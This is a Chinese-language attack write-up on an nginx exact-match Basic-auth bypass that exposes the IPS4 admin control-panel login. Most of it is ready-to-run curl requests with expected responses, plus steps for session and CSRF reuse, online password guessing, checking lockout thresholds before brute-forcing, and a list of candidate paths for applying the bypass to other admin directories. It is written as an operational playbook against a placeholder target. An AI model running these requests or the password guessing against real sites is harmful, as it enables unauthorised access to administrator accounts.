# nginx 精确匹配 location 的 Basic 认证绕过 → IPS4 ACP 登录面暴露

## 1. 原理

nginx 里常见这种写法：

```nginx
location = /admin/ {                 # 或 location ~ ^/admin/?$
    auth_basic           "private area";
    auth_basic_user_file /etc/nginx/.htpasswd_admin;
}
```

`location = /admin/` 只匹配 **空路径 `/admin/`**，不匹配 `/admin/index.php`。
如果写的是前缀式 `location /admin/ { ... }` 或 `location ^~ /admin/`，同目录下所有文件都会被保护，
本绕过不成立 —— 所以**这个判断是本条的核心**。

IPS4 的 ACP（Admin Control Panel）入口恰好是单点路由文件 `index.php`，
所有后台页面都走 `?app=<app>&module=<module>&controller=<controller>`，
因此 `/admin/index.php?...` 完全落在保护的缝里。

结果：未认证攻击者拿到完整的管理员登录表单（含 csrfKey、会话 cookie），
且默认 ACP 登录表单没有验证码，可以对该 URL 直接做口令尝试。

## 2. 三个请求：基线 / 绕过 / 负控

全部不带 `Authorization` 头，且必须钉死源站（本环境 DNS 泛解析）：

```bash
VHOST=forum.<target>          # 后台所在论坛域
IP=<DoH 查到的真实 A 记录>

# (a) 基线：证明 /admin/ 确实被 Basic 保护
curl -sk -D - -o /dev/null --resolve $VHOST:443:$IP "https://$VHOST/admin/"

# (b) 绕过：目录内真实入口文件，拿到 ACP 登录页
curl -sk -D - --resolve $VHOST:443:$IP \
  "https://$VHOST/admin/index.php?app=core&module=system&controller=login" -o acp_login.html

# (c) 负控：表单 action 指向的官方路径仍然 401
curl -sk -D - -o /dev/null --resolve $VHOST:443:$IP \
  -X POST "https://$VHOST/admin/?app=core&module=system&controller=login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'csrfKey=deadbeef&auth=admin&password=x&_processLogin=usernamepassword'
```

### 期望响应

(a) 基线：

```http
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Basic realm="private area"
Content-Length: 172
```

(b) 绕过（无任何 Authorization 头）：

```http
HTTP/1.1 200 OK
Content-Length: 7386
Set-Cookie: ips4_IPSSessionAdmin=<SESSION>; path=/; secure; HttpOnly
```

页面特征（IPS4 ACP 登录页）：

```html
<title>Войти</title>
<body class='ipsApp ipsApp_admin' id='elLogin'>
<input type="hidden" name="csrfKey" value="<CSRF>">
...
<form ... action="/admin/?app=core&module=system&controller=login">
```

(c) 负控：`401 Unauthorized` / 172B。

## 3. 证明登录处理器在跑（可做口令尝试）

```bash
# 复用 (b) 的 cookie 和 csrfKey
curl -sk -D - --resolve $VHOST:443:$IP \
  -b "ips4_IPSSessionAdmin=<SESSION>" \
  -X POST "https://$VHOST/admin/index.php?app=core&module=system&controller=login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'csrfKey=<CSRF>&auth=admin&password=NotARealPass123&_processLogin=usernamepassword'
```

期望：`200` + 7685B 左右，错误提示

```html
<div class='ipsMessage ipsMessage_error'>Имя пользователя, email адрес или пароль неверны...</div>
```

（本地化语言不同则文案不同，语义都是“用户名/邮箱或密码错误”。）

判据：错误文案出现在返回体 ⇒ IPS 已在该路径接受请求并完成一次口令比对，
而不是把静态页原样甩回来。此时才谈得上在线口令猜测。

## 4. 判据 / 阴性

| 现象 | 结论 |
|---|---|
| `/admin/` 401 + 挑战头，`/admin/index.php?...` 200 + `ips4_IPSSessionAdmin` | 绕过成立 |
| `/admin/` 与 `/admin/index.php` 都 401 | nginx 用的是前缀式 location，无本绕过 |
| `/admin/index.php` 200 但为前台/404/IPS 错误页 | 后台目录不是 /admin，或 ACP 目录被改名，换路径猜 |
| POST 返回 200 但无错误文案、内容长度与 GET 相同 | 请求没进登录处理器（缺 csrfKey / session 不匹配 / 参数名不符） |
| 返回 302 到 ACP 首页 | 口令命中，已登录 |

## 5. 失败时的常见原因

1. **没打源站**：本环境 DNS 为泛解析（fake-IP），必须 DoH 取真实 A 记录，
   用 `--resolve <host>:443:<ip>` 或代理 `CONNECT <ip>:443` 并带正确 Host/SNI；
   否则拿到的 401/默认站与目标无关。
2. **漏 query string**：部分 IPS 配置下，裸 `/admin/index.php` 只重定向到 ACP 首页路由，
   不渲染登录表单；带 `?app=core&module=system&controller=login` 才稳定。
3. **cookie / csrfKey 跨会话**：GET 与 POST 必须同一 `ips4_IPSSessionAdmin`，
   csrfKey 必须来自同一次 GET，否则报 CSRF 错或直接回登录页。
4. **账号锁定**：IPS 后台可配置失败次数锁定。爆破前先 2–3 发确认判据与锁号阈值。

## 6. 通用化：对任何 nginx Basic 保护的后台目录

先判保护形式，再列同目录真实入口文件：

```bash
# 候选（逐个试，看哪个从 401 变 200）
/admin/index.php
/admin/index.php?<后台默认 query>
/admin/login.php
/admin/index.html
/admin/./index.php        # 路径归一化差异，个别配置有效
/admin//index.php
```

判定统一为：**受保护路径返回 401 + `WWW-Authenticate`，而目录内真实文件返回 200 + 应用内容**。
若目录里没有可直达的真实文件（纯 SPA 静态 + API 前缀），则本绕过无价值 —— 转而去测 API 前缀。